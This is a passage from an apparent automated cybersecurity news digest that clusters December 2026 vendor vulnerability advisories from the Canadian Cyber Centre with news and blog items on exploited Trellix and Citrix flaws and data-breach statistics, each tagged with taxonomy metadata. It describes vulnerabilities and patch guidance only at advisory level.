Grafana security advisory (AV26-1303) Serial Number: AV26-1303 Date: December 24, 2026 As of December 22, 2026, Grafana is affected by vulnerabilities in the following products: Grafana Enterprise Prior to 12.4.18 Prior to 13.0.16 Prior to 13.1.13 Prior to 13.2.9 Prior to 13.3.4 Prior to 13.4.1 Grafana OSS Prior to 12.4.18 Prior to 13.0.16 Prior to 13.1.13 Prior to 13.2.9 Prior to 13.3.4 Prior to 13.4.1 The Cyber Centre encourages users and administrators to review the provided web link and apply any necessary updates as they become available. RCE in SQL Expressions via Memory Corruption Grafana Security Advisories Date modified: 2026-12-24
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: Grafana security advisory (AV26-1303)
  - Published: 2026-12-24T15:39:41+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/grafana-security-advisory-av26-1303

### Cluster 6448f88c4d — score 13

- Title: Tanium security advisory (AV26-1302)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-24T15:29:26+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/tanium-security-advisory-av26-1302
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
Tanium security advisory (AV26-1302) Serial Number: AV26-1302 Date: December 24, 2026 As of December 21, 2026, Tanium is affected by vulnerabilities in the following products: Cloud Workloads Prior to 1.0.791 Endpoint Configuration Toolset Solution Prior to 1.59.57 Prior to 1.71.25 Prior to 1.71.35 Prior to 1.83.17 Enforce Prior to 2.10.812 Prior to 3.0.414 Prior to 3.1.404 Patch Prior to 3.34.638 Reveal Prior to 2.5.179 Prior to 2.6.152 Tanium Server Prior to 7.8.2.1296 Prior to 7.8.4.1431 Prior to 7.9.3.5294 TanOS Prior to 1.8.6.0224 Prior to 1.9.0.0130 Prior to 1.9.1.0271 Threat Response Prior to 4.12.363 Prior to 4.17.344 Comply Prior to 2.24.175 Prior to 2.38.265 Prior to 2.40.337 Prior to 2.41.68 Enforce Client Extension (enforce-cx) Prior to 2.19.2340 Prior to 2.20.2124 Prior to 2.22.15 The Cyber Centre encourages users and administrators to review the provided web link and apply any necessary updates as they become available. All Advisories - Tanium Security Advisories Date modified: 2026-12-24
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: Tanium security advisory (AV26-1302)
  - Published: 2026-12-24T15:29:26+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/tanium-security-advisory-av26-1302

### Cluster 8ac3205b8a — score 13

- Title: MongoDB security advisory (AV26-1301)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-23T19:33:12+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/mongodb-security-advisory-av26-1301
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-155101
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- cve_ids: CVE-2026-155101
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
MongoDB security advisory (AV26-1301) Serial Number: AV26-1301 Date: December 23, 2026 As of December 22, 2026, MongoDB is affected by a vulnerability in the following product: Ops Manager Prior to or equal to 8.0.29 Prior to or equal to 9.0.3 The Cyber Centre encourages users and administrators to review the provided web links and apply any necessary updates as they become available. Security Related: Common Vulnerabilities and Exposures (CVEs) CVE Record Information - CVE-2026-155101 Alerts | MongoDB Date modified: 2026-12-23
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: MongoDB security advisory (AV26-1301)
  - Published: 2026-12-23T19:33:12+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/mongodb-security-advisory-av26-1301

### Cluster f571b77ba9 — score 13

- Title: Adobe security advisory (AV26-1300)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-23T15:53:14+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/adobe-security-advisory-av26-1300
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
Adobe security advisory (AV26-1300) Serial Number: AV26-1300 Date: December 23, 2026 As of December 22, 2026, Adobe is affected by a vulnerability in the following products: Adobe Experience Manager 6.5 Prior to or equal to Service Pack 26 Hotfix for GRANITE -77606 Adobe Experience Manager 6.5 LTS Prior to or equal to Service Pack 3 Hotfix for GRANITE -77606 Prior to or equal to Service Pack 2 Hotfix for GRANITE -77606 Prior to or equal to Service Pack 1 Hotfix for GRANITE -77606 Adobe DNG Software Development Kit (SDK) Prior to or equal to 1.7.1 build 2835 AEM 6.5 LTS Forms OSGi Prior to or equal to LTS SP3 HF (AEMForms-6.1.298) AEM 6.5 Forms OSGi Prior to or equal to 6.5.26.0 AEM Forms Cloud Service Prior to or equal to 2026.10.0 Adobe Photoshop 2027 Prior to or equal to 28.1 Adobe Photoshop 2026 Prior to or equal to 27.11.2 The Cyber Centre encourages users and administrators to review the provided web links and apply any necessary updates as they become available. Security update available for Adobe Experience Manager | APSB26-199 Adobe Security Bulletins and Advisories Date modified: 2026-12-23
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: Adobe security advisory (AV26-1300)
  - Published: 2026-12-23T15:53:14+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/adobe-security-advisory-av26-1300

### Cluster 7cf682c2c7 — score 13

- Title: PHP Group security advisory (AV26-1299)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-23T15:40:47+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/php-group-security-advisory-av26-1299
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
PHP Group security advisory (AV26-1299) Serial Number: AV26-1299 Date: December 23, 2026 As of December 17, 2026, PHP Group is affected by a vulnerability in the following product: PHP Prior to 8.2.37 Prior to 8.3.38 Prior to 8.4.29 Prior to 8.5.14 Prior to 8.6.1 The Cyber Centre encourages users and administrators to review the provided web links and apply any necessary updates as they become available. PHP Security Advisories PHP Security Releases Date modified: 2026-12-23
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: PHP Group security advisory (AV26-1299)
  - Published: 2026-12-23T15:40:47+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/php-group-security-advisory-av26-1299

### Cluster 26490152b0 — score 13

- Title: HPE security advisory (AV26-1298)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-23T15:30:27+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/hpe-security-advisory-av26-1298
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
HPE security advisory (AV26-1298) Serial Number: AV26-1298 Date: December 23, 2026 As of December 18, 2026, Hewlett Packard Enterprise (HPE) is affected by a vulnerability in the following product: HPE Integrated Lights-Out Prior to or equal to 1.25.02 Prior to or equal to 1.79 Prior to or equal to 3.22 The Cyber Centre encourages users and administrators to review the provided web links and apply any necessary updates as they become available. HPESBHF05205 rev.1 - HPE Integrated Lights-Out 6 (iLO 6), and HPE Integrated Lights-Out 5 (iLO 5) Using IPMI, Authentication Bypass Vulnerability HPE Security Bulletin Library Date modified: 2026-12-23
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: HPE security advisory (AV26-1298)
  - Published: 2026-12-23T15:30:27+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/hpe-security-advisory-av26-1298

### Cluster e3a54fd3f0 — score 13

- Title: TeamViewer security advisory (AV26-1297)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-23T12:58:44+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/teamviewer-security-advisory-av26-1297
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
TeamViewer security advisory (AV26-1297) Serial Number: AV26-1297 Date: December 23, 2026 As of December 22, 2026, TeamViewer is affected by vulnerabilities in the following products: TeamViewer Full Client (Linux) Prior to 15.85.6 Prior to 14.7.48901 Prior to 13.2.154041 TeamViewer Host (Linux) Prior to 15.85.6 Prior to 14.7.48901 Prior to 13.2.154041 TeamViewer Full Client (Windows) Prior to 15.64.14 TeamViewer Host (Windows) Prior to 15.64.14 The Cyber Centre encourages users and administrators to review the provided web links and apply any necessary updates as they become available. Security Update for Vulnerabilities in TeamViewer Clients Security bulletins | TeamViewer Date modified: 2026-12-23
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: TeamViewer security advisory (AV26-1297)
  - Published: 2026-12-23T12:58:44+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/teamviewer-security-advisory-av26-1297

### Cluster 234600ae3d — score 13

- Title: Webmin security advisory (AV26-1296)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-22T19:38:44+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/webmin-security-advisory-av26-1296
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
Webmin security advisory (AV26-1296) Serial Number: AV26-1296 Date: December 22, 2026 As of December 21, 2026, webmin is affected by a vulnerability in the following products: webmin Prior to or equal to 2.680 Usermin Prior to or equal to 2.580 The Cyber Centre encourages users and administrators to review the provided web links and apply any necessary updates as they become available. Webmin 2.680 and Usermin 2.580 released Webmin versions released Date modified: 2026-12-22
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: Webmin security advisory (AV26-1296)
  - Published: 2026-12-22T19:38:44+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/webmin-security-advisory-av26-1296

### Cluster c8bdc82636 — score 13

- Title: ServiceNow security advisory (AV26-1285) – Update 1
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-22T19:30:48+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/servicenow-security-advisory-av26-1285
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: active_exploitation
- cve_ids: CVE-2026-138442
- urgency_signals: actively_exploited
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- threat_categories: active_exploitation
- cve_ids: CVE-2026-138442
- urgency_signals: actively_exploited
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
ServiceNow security advisory (AV26-1285) – Update 1 Serial Number: AV26-1285 Date: December 18, 2026 Updated: December 22, 2026 As of December 17, 2026, ServiceNow is affected by vulnerabilities in the following product: ServiceNow AI Platform Prior to Australia Patch 5a W46 Prior to Australia Patch 5b W46 Prior to Australia Patch 5c Prior to Australia Patch 6 W46 Prior to Australia Patch 6m W46 Prior to Australia Patch 7 W46 Prior to Australia Patch 8 W46 Prior to Australia Patch 9 Prior to Brazil Patch 2m Prior to Brazil Patch 2 W46 Prior to Zurich Patch 12 W46 Prior to Zurich Patch 12a W46 Prior to Zurich Patch 12m W46 Prior to Zurich Patch 13 W46 Open-source reporting indicates that CVE-2026-138442 is being exploited in the wild. Update 1 On December 22, 2026, Cybersecurity and Infrastructure Security Agency (CISA) added CVE-2026-138442 to their Known Exploited Vulnerabilities (KEV) Catalog. The Cyber Centre encourages users and administrators to review the provided web links and apply any necessary updates as they become available. [Security Advisory] December 2026 CVE Advisory Notification ServiceNow security advisories CISA KEV: CVE-2026-138442 Date modified: 2026-12-22
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: ServiceNow security advisory (AV26-1285) – Update 1
  - Published: 2026-12-22T19:30:48+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/servicenow-security-advisory-av26-1285

### Cluster 82e587a7b6 — score 13

- Title: Apple security advisory (AV26-1294) - Update 1
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-22T18:40:46+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/apple-security-advisory-av26-1294
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: active_exploitation
- cve_ids: CVE-2026-145459
- urgency_signals: actively_exploited
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- threat_categories: active_exploitation
- cve_ids: CVE-2026-145459
- urgency_signals: actively_exploited
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
Apple security advisory (AV26-1294) - Update 1 Serial Number: AV26-1294 Date: December 22, 2026 As of December 21, 2026, Apple is affected by vulnerabilities in the following products: IOS and iPadOS Prior to 27.3.1 iPadOS 2 Prior to 6.7.5 IOS and iPadOS Prior to 18.7.13 iPadOS Prior to 17.7.12 macOS Golden Gate Prior to 27.3.1 macOS Tahoe Prior to 26.7.5 macOS Sequoia Prior to 15.8.5 macOS Sonoma 1 Prior to 4.8.10 tvOS Prior to 27.3.1 watchOS Prior to 27.3.1 watchOS Prior to 26.6.2 visionOS Prior to 27.3.1 Safari Prior to 27.3.1 HomeView Software Prior to 27.3.1 HomePod Software Prior to 27.3.1 Apple indicates that CVE-2026-145459 is exploited in the wild. Update 1 On December 22, 2026, Cybersecurity and Infrastructure Security Agency (CISA) CVE-2026-145459 to their Known Exploited Vulnerabilities (KEV) Catalog. The Cyber Centre encourages users and administrators to review the provided web link and apply any necessary updates as they become available. Apple security releases CISA KEV: CVE-2026-145459 Date modified: 2026-12-22
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: Apple security advisory (AV26-1294) - Update 1
  - Published: 2026-12-22T18:40:46+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/apple-security-advisory-av26-1294

### Cluster 648d098220 — score 13

- Title: Samba security advisory (AV26-1295)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-22T16:30:17+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/samba-security-advisory-av26-1295
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- cve_ids: CVE-2026-125632
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- cve_ids: CVE-2026-125632
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
Samba security advisory (AV26-1295) Serial Number: AV26-1295 Date: December 22, 2026 As of December 22, 2026, Samba is affected by a vulnerability in the following product: Samba Prior to 4.25.4 Prior to 4.24.11 Prior to 4.23.15 Prior to 4.22 The Cyber Centre encourages users and administrators to review the provided web links and apply any necessary updates as they become available. CVE-2026-125632 - Red Hat Customer Portal Samba CVE-2026-125632.html Samba Security Releases Date modified: 2026-12-22
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: Samba security advisory (AV26-1295)
  - Published: 2026-12-22T16:30:17+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/samba-security-advisory-av26-1295

### Cluster 8eb75913e1 — score 13

- Title: Trellix security advisory (AV26-1293)
- Source: Canadian Centre for Cyber Security (government_authoritative)
- Published: 2026-12-22T14:16:57+00:00
- Link: https://cyber.gc.ca/en/alerts-advisories/trellix-security-advisory-av26-1293
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: active_exploitation
- urgency_signals: actively_exploited
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- threat_categories: active_exploitation
- urgency_signals: actively_exploited
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Full body

```
Trellix security advisory (AV26-1293) Serial Number: AV26-1293 Date: December 22, 2026 As of December 14, 2026, Trellix is affected by vulnerabilities in the following products: Trellix HX Primary Prior to 10.0.5 Prior to 5.3.3 Trellix HX-DMZ Prior to 10.0.5 Trellix indicates that a vulnerability impacting Trellix HX is exploited in the wild. The Cyber Centre encourages users and administrators to review the provided web links and apply any necessary updates as they become available. Security Update for Trellix HX Appliances Trellix Trust Center Date modified: 2026-12-22
```

#### Corroborating sources (1)

- **Canadian Centre for Cyber Security** (government_authoritative)
  - Title: Trellix security advisory (AV26-1293)
  - Published: 2026-12-22T14:16:57+00:00
  - Link: https://cyber.gc.ca/en/alerts-advisories/trellix-security-advisory-av26-1293

### Cluster 315924d12e — score 13

- Title: 90+ Data Breach Statistics for 2027 (+ What They Mean)
- Source: Huntress (detection_response_operations)
- Published: 2026-12-28T17:00:00+00:00
- Link: https://www.huntress.com/blog/data-breach-statistics
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: data_breach, phishing_social_eng, ransomware_extortion
- affected_industries: financial_services
- affected_products: Anthropic/Claude, OpenAI/ChatGPT
- urgency_signals: no_patch_yet
- content_type: incident_report
- confidence_tier: tier_2_operator

#### Primary article taxonomy
- threat_categories: ransomware_extortion, phishing_social_eng, data_breach
- affected_industries: financial_services
- affected_products: OpenAI/ChatGPT, Anthropic/Claude
- urgency_signals: no_patch_yet
- content_type: incident_report
- confidence_tier: tier_2_operator

#### Summary

```
Wondering what attackers target most? Explore key data breach statistics, real cleanup costs, and practical steps you can take to keep your business safe.
```

#### Full body

```
Home Blog 90+ Data Breach Statistics: Trends, Common Causes, & How to Protect Your Business Last Updated: December 28, 2026 90+ Data Breach Statistics: Trends, Common Causes, & How to Protect Your Business By: Brenda Buckman On This Page Table of Contents Contents Top data breach statistics Summarize with AI Summarize ChatGPT Claude Perplexity Google AI The big one is coming. And no, we don’t mean an earthquake. Most security leaders in regulated industries think a cyberattack is coming. In a recent Huntress survey, 93% said they expect one in the next 12 months , and nearly half have already had a major attack, like ransomware or a data breach. The data breach statistics below back those concerns up. Breach notices in the first half of 2026 already topped the total for all of 2025, and the average breach now costs a record $4.99 million . Threat actors are putting AI to work, too. More than one in four organizations hit by a malicious attack say AI played a role, and those breaches cost about $1 million more on average. We’ve pulled together the latest numbers on what’s causing breaches, which industries get hit hardest, what breaches cost, and what you can do to lower your risk. The top data breach statistics businesses should know The Identity Theft Resource Center (ITRC) defines a data breach as “when unauthorized individuals access and/or remove personal information from the place where it is stored.” In other words, it’s any time someone gets into data they shouldn’t have access to, usually with malicious intentions. Recent data breaches show threat actors still rely on familiar ways in, like phishing and stolen logins. They’re also moving faster on unpatched systems and using AI to scale up their attacks. Below are key cybersecurity statistics that show where data breaches stand heading into 2027. Nearly half (49%) of organizations in regulated industries don’t have a dedicated internal cybersecurity team. That includes 47% of organizations with budgets of $10 million or more. ( Huntress ) Half of security leaders in regulated industries say a breach or cyber incident disrupted their organization, and about a third (34%) report a direct financial loss. ( Huntress ) US organizations reported 1,803 data compromises in the first half of 2026, putting the year on pace for about 3,600. That would beat 2025’s total of 3,321 and set a new record. ( ITRC ) Victim notices reached about 471.2 million in the first half of 2026, more than the 297.5 million sent in all of 2025. ( ITRC ) The global average cost of a data breach hit a record $4.99 million in 2026, up 12% from the year before. ( IBM ) Exploiting software vulnerabilities is now the most common way attackers get in, at 31% of breaches. That’s ahead of stolen credentials for the first time. ( Verizon ) More than one in four organizations hit by a malicious attack say AI played a role, up 56% from the year before. ( IBM ) The impact and cost of a data breach Data breaches hurt organizations long after the initial attack. Downtime and lost data cost money right away. Lost contracts, stretched security teams, and compliance pressure keep costing long after systems are back up. Here’s what breaches are costing organizations right now, from lost revenue and contracts to ransom payments. Compliance demands come with their own costs. Over the past year, 37% of IT leaders saw security team burnout or turnover, and 21% lost a contract or business opportunity due to compliance work. ( Huntress ) For 27% of organizations, cyberattacks cost between $100,001 and $500,000 per year. ( Huntress ) Cyber insurance policies most commonly cover data recovery (81%), data breaches (80%), and ransomware (63%). ( Huntress ) In the US, the average cost of a data breach reached $11.5 million in 2026. ( IBM ) Breaches involving AI-driven attacks cost about $1 million more than average, pushing them past $6 million. ( IBM ) Slow response is expensive. Breaches that took more than 200 days to identif
```

#### Corroborating sources (1)

- **Huntress** (detection_response_operations)
  - Title: 90+ Data Breach Statistics for 2027 (+ What They Mean)
  - Published: 2026-12-28T17:00:00+00:00
  - Link: https://www.huntress.com/blog/data-breach-statistics
  - Summary: Wondering what attackers target most? Explore key data breach statistics, real cleanup costs, and practical steps you can take to keep your business safe.

### Cluster 714ee08086 — score 13

- Title: Attackers Exploit 3 Critical Trellix HX Flaws, Including a CVSS 10.0 Command Execution Flaw
- Source: The Hacker News (cyber_news_breach_reporting)
- Published: 2026-12-24T09:24:16+00:00
- Link: https://thehackernews.com/2026/12/attackers-exploit-3-critical-trellix-hx.html
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-107101

#### Cluster taxonomy (union across members)
- threat_categories: zero_day
- affected_industries: financial_services
- affected_products: Linux kernel
- cve_ids: CVE-2026-107101, CVE-2026-107105, CVE-2026-13403
- urgency_signals: critical_cvss, preauth_unauth, zero_day
- content_type: news_report
- confidence_tier: tier_4_news

#### Primary article taxonomy
- threat_categories: zero_day
- affected_industries: financial_services
- affected_products: Linux kernel
- cve_ids: CVE-2026-107101, CVE-2026-107105, CVE-2026-13403
- urgency_signals: zero_day, preauth_unauth, critical_cvss
- content_type: news_report
- confidence_tier: tier_4_news

#### Summary

```
Multiple security vulnerabilities impacting Trellix HX appliances have come under active exploitation, European cybersecurity agencies have warned. The three critical-severity security flaws are listed below - CVE-2026-107101 (CVSS score: 9.2) - An authentication bypass via host header injection vulnerability that could allow an attacker to gain access to protected information.
```

#### Full body

```
Attackers Exploit 3 Critical Trellix HX Flaws, Including a CVSS 10.0 Command Execution Flaw  Ravie Lakshmanan  Dec 24, 2026 Zero-Day / Vulnerability Multiple security vulnerabilities impacting Trellix HX appliances have come under active exploitation, European cybersecurity agencies have warned. The three critical-severity security flaws are listed below - CVE-2026-107101 (CVSS score: 9.2) - An authentication bypass via host header injection vulnerability that could allow an attacker to gain access to protected information. CVE-2026-107105 (CVSS score: 9.2) - An authentication bypass vulnerability that could allow a remote attacker to send crafted data to the HX console to circumvent authorization controls and upload arbitrary files to the security content update directory with no restrictions. CVE-2026-13403 (CVSS core: 10.0) - A Server-Side Request Forgery (SSRF) vulnerability that could allow an unauthenticated attacker to execute arbitrary commands on the Trellix HX Console. "The vulnerabilities can be exploited without authentication," the Netherlands National Cyber Security Centre (NCSC-NL) said in an advisory. "It is known from reliable sources that these vulnerabilities were exploited." As of writing, all three vulnerabilities have been added to the European Union Known Exploited Vulnerabilities (KEV) catalog as of December 16, 2026 - CVE-2026-107101 - EUVD-2026-155652 CVE-2026-107105 - EUVD-2026-155651 CVE-2026-13403 - EUVD-2026-155649 Trellix, in its own advisory, said it has released updates to "remediate a zero-day vulnerability" for which it received reports of active exploitation from a "small number of HX customers." The vulnerability, it added, could allow an unauthenticated user to gain control of an internet-facing HX appliance. Zero-day exploitation was confirmed by Trellix on December 5, 2026. Besides urging customers to immediately apply the patches, the cybersecurity company is urging them to perform the following steps - Disconnect HX-DMZ appliances from the network and apply the latest patch, HX-DMZ HF1. Contact Trellix for indicators of compromise (IOCs) and check environments for signs of exploitation. Rotate PKI keys and redeploy agents if any evidence of compromise is detected. Limit direct internet access to the controller. Restrict WebUI and SSH access to trusted IP address ranges. Limit access to management port 3000. "Whether a system is actually vulnerable to access from the internet depends on the network architecture and the configured firewall rules," NCSC-NL said. "Shielding the management interface and the associated endpoints on a separate management network limits external accessibility and, consequently, exposure to exploitation." Found this article interesting? Follow us on Google News , Twitter and LinkedIn to read more exclusive content we post. SHARE      Tweet  Share  Share  Share SHARE  Cyber Attack , endpoint security , network security , Patch Management , Vulnerability , Zero-Day ⚡ Top Stories This Week Google Finds New Way to Trigger Critical Linux Kernel Flaw Without Multipath TCP Hackers Exploit Two Acronis Backup Plugin Flaws Threatening Linux Hosting Servers Hackers Exploit Eight Mitel MiCollab and MiVoice Flaws, Including Critical RCE Bugs Critical LiteLLM Proxy Flaws Enable Admin Takeover and AI Provider API Key Theft Apache Traffic Server Patches 39 Vulnerabilities, Including Two CVSS 3.1 Flaws Scoring 10.0 1Password Hack Began With a Fake Job Interview and Led to Customer Account Data Theft Critical ServiceNow AI Platform Bug Exploited in Attacks Allows Unauthenticated Code Execution Critical VMware Flaws Could Enable VM Escape and Arbitrary Code Execution on Hosts Critical Node.js 26 JSON.parse Flaw Could Allow Unauthenticated Remote Code Execution ThreatsDay: 18-Second Account Hijack, AI-Powered Bank Hacks, 100+ Critical Flaws and 17 More Stories PHP Patches 5 Critical Flaws, Including Decades-Old Command Execution Bugs in Its Apache Module Candiru-Linked
```

#### Corroborating sources (1)

- **The Hacker News** (cyber_news_breach_reporting)
  - Title: Attackers Exploit 3 Critical Trellix HX Flaws, Including a CVSS 10.0 Command Execution Flaw
  - Published: 2026-12-24T09:24:16+00:00
  - Link: https://thehackernews.com/2026/12/attackers-exploit-3-critical-trellix-hx.html
  - Summary: Multiple security vulnerabilities impacting Trellix HX appliances have come under active exploitation, European cybersecurity agencies have warned. The three critical-severity security flaws are listed below - CVE-2026-107101 (CVSS score: 9.2) - An authentication bypass via host header injection vulnerability that could allow an attacker to gain access to protected information.

### Cluster fd65644d22 — score 13

- Title: Citrix XenMobile Fixes Apache Axis CVE-2026-90436 Exposure
- Source: Brandefense (vendor_research_secondary)
- Published: 2026-12-29T00:49:07+00:00
- Link: https://brandefense.io/security-news/citrix-xenmobile-cve-2026-90436-fix/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-90436

#### Cluster taxonomy (union across members)
- affected_products: Atlassian Confluence, GitHub
- cve_ids: CVE-2026-90436
- urgency_signals: preauth_unauth
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- affected_products: Atlassian Confluence, GitHub
- cve_ids: CVE-2026-90436
- urgency_signals: preauth_unauth
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Citrix says XenMobile Server releases before 10.15 Rolling Patch 15 and 10.16 Rolling Patch 10 are affected. It reports exploitation on unmitigated instances and urges an update.
```

#### Full body

```
Security News Vulnerability Advisory Citrix XenMobile Fixes Apache Axis CVE-2026-90436 Exposure Citrix XenMobile CVE-2026-90436 affects older 10.15 and 10.16 rolling patches. Check your server version, apply Citrix's hotfix, and verify remediation. By Brandefense Research Team Reviewed by Brandefense Analyst Team Published 29 December 2026 Reading time 3 min read Citrix XenMobile CVE-2026-90436 affects self-managed XenMobile Server installations before 10.15 Rolling Patch 15 and 10.16 Rolling Patch 10. Citrix’s 28 December 2026 advisory urges affected customers to install the appropriate hotfix promptly. It also says exploitation has been observed on unmitigated instances. Administrators should identify their running branch and rolling patch, then schedule the corresponding update. A vulnerability intelligence platform can support the prioritization workflow. The Citrix advisory, rather than a generic Apache Axis version check, determines the XenMobile fix. Citrix XenMobile CVE-2026-90436: Which Versions Need the Hotfix? Citrix lists two affected XenMobile Server branches. Each branch has its own minimum fixed rolling patch, so compare the deployed version with the matching row. Citrix-managed Citrix Endpoint Management cloud services have already received the required remediation, according to the same advisory. XenMobile Server branch Affected releases Minimum fixed release 10.15 Before Rolling Patch 15 10.15 Rolling Patch 15 Hotfix or later 10.15 release 10.16 Before Rolling Patch 10 10.16 Rolling Patch 10 Hotfix or later 10.16 release Citrix says customers using its managed cloud service need no action to remediate this CVE . That statement does not apply to a customer-managed XenMobile Server. Inventory the hosting model before deciding whether an installation needs a patch. Why Does the Apache Axis Flaw Matter Here? Apache’s CVE record describes unsafe reflection during deserialization of an inbound SOAP fault in Axis 1.x. A remote unauthenticated actor can cause class loading and instantiation before a service’s authentication handlers run. Apache says a suitable class on the application classpath can make remote code execution possible. Apache rates the underlying flaw critical and says Axis 1.x through 1.4 is affected. Its record carries a CISA ADP CVSS 3.1 base score of 9.8 Critical, with no CVSS 4.0 score. That library scope is broader than Citrix’s product-specific XenMobile version table. Our Apache Axis CVE-2026-90436 profile covers the separate Confluence Data Center impact. What Should XenMobile Administrators Do Now? Citrix reports observed exploitation on unmitigated XenMobile Server instances. CISA added CVE-2026-90436 to its Known Exploited Vulnerabilities catalog on 18 November 2026. Together, these sources support prioritizing an exposed, affected installation for immediate remediation. XenMobile remediation checklist Identify the deployment Record whether it is customer-managed XenMobile Server or the Citrix-managed cloud service. Check the branch Compare the installed 10.15 or 10.16 rolling patch against Citrix’s affected-version table. Apply the relevant hotfix Install 10.15 Rolling Patch 15 Hotfix or 10.16 Rolling Patch 10 Hotfix, as appropriate. Verify completion Confirm the running branch and patch level after the change, and review access and security monitoring. Citrix also says 